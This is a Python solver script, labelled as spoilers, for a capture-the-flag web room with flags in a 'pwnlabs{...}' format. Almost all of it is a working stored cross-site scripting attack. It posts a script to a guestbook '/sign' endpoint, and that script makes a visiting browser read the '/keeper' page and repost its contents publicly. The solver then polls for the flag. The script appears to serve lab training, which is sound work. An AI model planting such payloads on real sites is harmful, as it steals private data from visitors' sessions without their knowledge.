"""SPOILERS. Solves the room: python solve.py http://127.0.0.1:<port>"""
import re
import sys
import time

import requests

script = """<script>
fetch('/keeper').then(r => r.text()).then(t => fetch('/sign', {method: 'POST', body: new URLSearchParams({name: 'copy', text: t})}))
</script>"""
requests.post(sys.argv[1] + "/sign", data={"name": "me", "text": script}, timeout=10)
for _ in range(60):
    time.sleep(1)
    if found := re.findall(r"pwnlabs\{\w+\}", requests.get(sys.argv[1], timeout=10).text):
        print(found[0])
        break
